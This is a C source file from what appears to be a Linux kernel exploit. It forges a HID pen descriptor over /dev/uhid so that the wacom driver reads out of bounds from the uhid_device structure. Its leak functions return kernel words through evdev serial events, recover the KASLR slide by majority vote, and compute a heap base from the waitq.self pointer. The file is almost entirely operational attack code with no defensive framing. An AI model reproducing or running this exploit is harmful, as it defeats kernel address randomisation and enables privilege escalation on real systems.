#include "anchor.h"
#include "uhid.h"

#include <dirent.h>
#include <sys/ioctl.h>

#define KOZ_MAX_EV 64

/* Pen/Digitizer descriptor with a forged ToolSerial usage range.  The
 * range maximum selects which 32-bit word of the uhid_device the wacom
 * driver ends up indexing. */
static const uint8_t koz_anchor_tpl[] = {
    0x05, 0x0d, 0x09, 0x02, 0xa1, 0x01,             /* Digitizer / Pen */
    0x05, 0x0d, 0x09, 0x20, 0xa1, 0x00,             /* Stylus */
    0x85, 0x01,                                     /* Report ID 1 */
    0x05, 0x0d, 0x09, 0x32, 0x15, 0x00, 0x25, 0x01, /* InRange */
    0x75, 0x08, 0x95, 0x01, 0x81, 0x02,
    0x05, 0x0d, 0x1a, 0x00, 0x01,                   /* usage min */
    0x2a, 0x00, 0x00,                               /* usage max (patched) */
    0x09, 0x5b,                                     /* ToolSerial */
    0x15, 0x00, 0x27, 0xff, 0xff, 0xff, 0x7f,
    0x75, 0x20, 0x95, 0x01, 0x81, 0x02,
    0xc0, 0xc0
};

static int koz_anchor_rdesc(unsigned idx, uint8_t *out, size_t cap) {
    unsigned umax = 0x0100 + idx - 1;

    if (sizeof(koz_anchor_tpl) > cap)
        return -1;
    memcpy(out, koz_anchor_tpl, sizeof(koz_anchor_tpl));
    for (size_t i = 0; i + 4 < sizeof(koz_anchor_tpl); i++) {
        if (out[i] == 0x2a && out[i + 3] == 0x09 && out[i + 4] == 0x5b) {
            out[i + 1] = umax & 0xff;
            out[i + 2] = umax >> 8;
            return (int)sizeof(koz_anchor_tpl);
        }
    }
    return -1;
}

int koz_event_snapshot(char names[KOZ_MAX_EV][16]) {
    DIR *d = opendir("/dev/input");
    struct dirent *de;
    int n = 0;

    if (!d)
        return 0;
    while ((de = readdir(d)) != NULL && n < KOZ_MAX_EV) {
        if (strncmp(de->d_name, "event", 5) != 0)
            continue;
        snprintf(names[n], 16, "%s", de->d_name);
        n++;
    }
    closedir(d);
    return n;
}

static int koz_old_has(const char names[KOZ_MAX_EV][16], int n,
                       const char *name) {
    for (int i = 0; i < n; i++)
        if (strcmp(names[i], name) == 0)
            return 1;
    return 0;
}

/* Find the evdev node that just appeared and whose phys matches.  When a
 * name hint is given, prefer the node whose evdev name contains it (the
 * wacom touch input is named "... Finger"). */
int koz_event_find_new(const char old[KOZ_MAX_EV][16], int nold,
                       const char *phys, const char *name_hint,
                       char *out, size_t cap) {
    char cur[KOZ_MAX_EV][16], first[64] = "";
    int n = koz_event_snapshot(cur);

    for (int i = 0; i < n; i++) {
        char path[64], got[64] = {0}, name[64] = {0};
        int fd;

        if (koz_old_has(old, nold, cur[i]))
            continue;
        snprintf(path, sizeof(path), "/dev/input/%s", cur[i]);
        fd = open(path, O_RDONLY | O_CLOEXEC);
        if (fd < 0)
            continue;
        if (ioctl(fd, EVIOCGPHYS(sizeof(got) - 1), got) < 0 ||
            strstr(got, phys) == NULL) {
            close(fd);
            continue;
        }
        ioctl(fd, EVIOCGNAME(sizeof(name) - 1), name);
        close(fd);
        if (!first[0])
            snprintf(first, sizeof(first), "%s", path);
        if (name_hint && *name_hint && strstr(name, name_hint)) {
            snprintf(out, cap, "%s", path);
            return 0;
        }
    }
    if (first[0]) {
        snprintf(out, cap, "%s", first);
        return 0;
    }
    return -1;
}

/* Create a fresh HID device on an existing /dev/uhid fd.  The fd's
 * uhid_device (and thus the waitq.self pointer the forged index leaks)
 * stays at the same address for the life of the fd, across
 * UHID_DESTROY/CREATE2 cycles.  That lets the low and high halves of
 * waitq.self be read from the very same object, so the anchor base does
 * not depend on slab reuse. */
int koz_anchor_create_on(struct koz_anchor *a, int fd, unsigned idx) {
    char old[KOZ_MAX_EV][16];
    uint8_t rdesc[64];
    int nold, rlen;

    memset(a, 0, sizeof(*a));
    a->fd = fd;
    a->evfd = -1;
    a->idx = idx;
    /* index before pid: wacom compares phys up to the last '/'
     * (hid_compare_device_paths), so every anchor index needs its own
     * shared-data key; pid-first made all indices siblings. */
    snprintf(a->phys, sizeof(a->phys), "koz-anchor/%u/%d", idx, (int)getpid());

    rlen = koz_anchor_rdesc(idx, rdesc, sizeof(rdesc));
    if (rlen < 0)
        return -1;
    nold = koz_event_snapshot(old);

    if (koz_uhid_create_dev(fd, KOZ_ANCHOR_NAME, a->phys, 0x2200 + idx,
                            rdesc, (uint16_t)rlen) < 0) {
        KOZ_LOG("[anchor] create failed idx=%u errno=%d", idx, errno);
        return -1;
    }
    if (!koz_uhid_wait_start(fd, koz_now_ms() + 2500)) {
        KOZ_LOG("[anchor] start timeout idx=%u", idx);
        koz_uhid_destroy(fd);
        return -1;
    }

    for (int t = 0; t < 60; t++) {
        (void)koz_uhid_pump(fd);
        if (koz_event_find_new(old, nold, a->phys, "", a->node,
                               sizeof(a->node)) == 0)
            break;
        usleep(50000);
    }
    if (!a->node[0]) {
        KOZ_LOG("[anchor] no evdev idx=%u phys=%s", idx, a->phys);
        koz_uhid_destroy(fd);
        return -1;
    }

    a->evfd = open(a->node, O_RDONLY | O_NONBLOCK | O_CLOEXEC);
    if (a->evfd < 0) {
        KOZ_LOG("[anchor] open %s failed errno=%d", a->node, errno);
        koz_uhid_destroy(fd);
        return -1;
    }
    {
        char nm[64] = {0};

        ioctl(a->evfd, EVIOCGNAME(sizeof(nm) - 1), nm);
        KOZ_LOG("[anchor] idx=%u node=%s name=%s", idx, a->node, nm);
    }
    return 0;
}

/* Tear down the HID device but keep the fd (and its uhid_device) open. */
void koz_anchor_destroy_on(struct koz_anchor *a) {
    if (a->evfd >= 0)
        close(a->evfd);
    a->evfd = -1;
    if (a->fd >= 0)
        koz_uhid_destroy(a->fd);
    a->node[0] = 0;
}

int koz_anchor_create(struct koz_anchor *a, unsigned idx) {
    int fd = koz_uhid_open();

    if (fd < 0)
        return -1;
    if (koz_anchor_create_on(a, fd, idx) < 0) {
        close(fd);
        return -1;
    }
    return 0;
}

void koz_anchor_close(struct koz_anchor *a) {
    if (!a)
        return;
    koz_anchor_destroy_on(a);
    if (a->fd >= 0)
        close(a->fd);
    a->fd = -1;
}

static void koz_ev_drain(int fd) {
    struct input_event ev;

    while (read(fd, &ev, sizeof(ev)) == (ssize_t)sizeof(ev))
        ;
}

static int koz_ev_msc(int fd, unsigned *out, long ms) {
    long long end = koz_now_ms() + ms;

    while (koz_now_ms() < end) {
        struct input_event ev;
        ssize_t n = read(fd, &ev, sizeof(ev));

        if (n == (ssize_t)sizeof(ev)) {
            if (ev.type == EV_MSC && ev.code == MSC_SERIAL) {
                *out = (unsigned)ev.value;
                return 0;
            }
        } else if (n < 0 && (errno == EAGAIN || errno == EWOULDBLOCK)) {
            usleep(2000);
        } else if (n < 0 && errno == EINTR) {
            continue;
        }
    }
    return -1;
}

int koz_anchor_read32(struct koz_anchor *a, unsigned *out) {
    static const uint8_t report[6] = { 1, 1, 0, 0, 0, 0 };

    for (int t = 0; t < 3; t++) {
        koz_ev_drain(a->evfd);
        if (koz_uhid_input2(a->fd, report, sizeof(report)) < 0)
            return -1;
        if (koz_ev_msc(a->evfd, out, 500) == 0)
            return 0;
    }
    return -1;
}

int koz_anchor_writable(struct koz_anchor *a) {
    static const uint8_t report[2] = { 1, 1 };

    return koz_uhid_input2(a->fd, report, sizeof(report)) == 0;
}

/* Anchor creation is occasionally racy: the wacom probe may not expose
 * the evdev node for a given uhid instance.  Retry the whole anchor a few
 * times instead of failing the leak. */
static int koz_leak_word(unsigned idx, unsigned *out) {
    for (int attempt = 0; attempt < 5; attempt++) {
        struct koz_anchor t;
        int rc;

        memset(&t, 0, sizeof(t));
        t.fd = -1;
        t.evfd = -1;
        if (koz_anchor_create(&t, idx) < 0) {
            koz_anchor_close(&t);
            usleep(30000);
            continue;
        }
        rc = koz_anchor_read32(&t, out);
        koz_anchor_close(&t);
        if (rc == 0) {
            KOZ_LOG("[leak] idx=%u value=%#x attempt=%d", idx, *out,
                    attempt + 1);
            return 0;
        }
        usleep(30000);
    }
    KOZ_LOG("[leak] idx=%u failed after retries", idx);
    return -1;
}

int koz_leak_slide(unsigned long long *slide) {
    unsigned long long cand[5];
    int seeds = 0, votes = 0;
    unsigned long long best = 0;

    /* The worker.func leak is cheap but not infallible; take several
     * independent seeds and only accept a slide that a majority agrees
     * on (OneKey's 99491 stage does the same with seeds/votes). */
    for (int i = 0; i < 5; i++) {
        unsigned lo = 0, hi = 0;
        unsigned long long w, s;

        if (koz_leak_word(KOZ_IDX_OF(KOZ_UHID_WORKER_FUNC), &lo) < 0)
            continue;
        if (koz_leak_word(KOZ_IDX_OF(KOZ_UHID_WORKER_FUNC + 4), &hi) < 0)
            continue;
        w = ((unsigned long long)hi << 32) | lo;
        if ((w >> 48) != 0xffff)
            continue;
        s = w - KOZ_LINK_UHID_WORKER;
        if ((s & 0x1fffffULL) != 0)
            continue;
        cand[seeds++] = s;
    }
    for (int i = 0; i < seeds; i++) {
        int c = 0;

        for (int j = 0; j < seeds; j++)
            if (cand[j] == cand[i])
                c++;
        if (c > votes) {
            votes = c;
            best = cand[i];
        }
    }
    KOZ_LOG("[leak] slide seeds=%d votes=%d value=%#llx", seeds, votes,
            best);
    if (votes < 3)
        return -1;
    *slide = best;
    return 0;
}

/* The uhid_device behind one fd never moves: UHID_DESTROY only tears
 * down the hid_device and frees rd_data, while the struct (and its
 * waitq.self) lives until close(fd).  So create/read/destroy/create with
 * a different index on the SAME fd gives the low and high halves of the
 * same pointer -- no slab-reuse guess, no 4 GB window mismatch. */
int koz_leak_host(struct koz_anchor *host, unsigned long long *base) {
    unsigned idx_lo = KOZ_IDX_OF(KOZ_UHID_WAITQ_SELF);
    unsigned idx_hi = KOZ_IDX_OF(KOZ_UHID_WAITQ_SELF + 4);
    int fd = koz_uhid_open();

    if (fd < 0)
        return -1;

    for (int attempt = 0; attempt < 12; attempt++) {
        unsigned lo = 0, hi = 0, lo2 = 0;
        unsigned long long b;

        if (koz_anchor_create_on(host, fd, idx_lo) < 0) {
            usleep(20000);
            continue;
        }
        if (koz_anchor_read32(host, &lo) < 0) {
            koz_anchor_destroy_on(host);
            continue;
        }
        koz_anchor_destroy_on(host);

        if (koz_anchor_create_on(host, fd, idx_hi) < 0) {
            usleep(20000);
            continue;
        }
        if (koz_anchor_read32(host, &hi) < 0) {
            koz_anchor_destroy_on(host);
            continue;
        }
        koz_anchor_destroy_on(host);

        if (koz_anchor_create_on(host, fd, idx_lo) < 0) {
            usleep(20000);
            continue;
        }
        if (koz_anchor_read32(host, &lo2) < 0) {
            koz_anchor_destroy_on(host);
            continue;
        }
        KOZ_LOG("[cal] lo=%#x/%#x hi=%#x", lo, lo2, hi);
        if (lo != lo2) {
            koz_anchor_destroy_on(host);
            continue;
        }
        b = (((unsigned long long)hi << 32) | lo2) - KOZ_UHID_WAITQ_SELF;
        if ((b & 0x3fffULL) != 0 || (b >> 48) != 0xffff) {
            koz_anchor_destroy_on(host);
            continue;
        }
        *base = b;
        return 0;
    }
    close(fd);
    return -1;
}
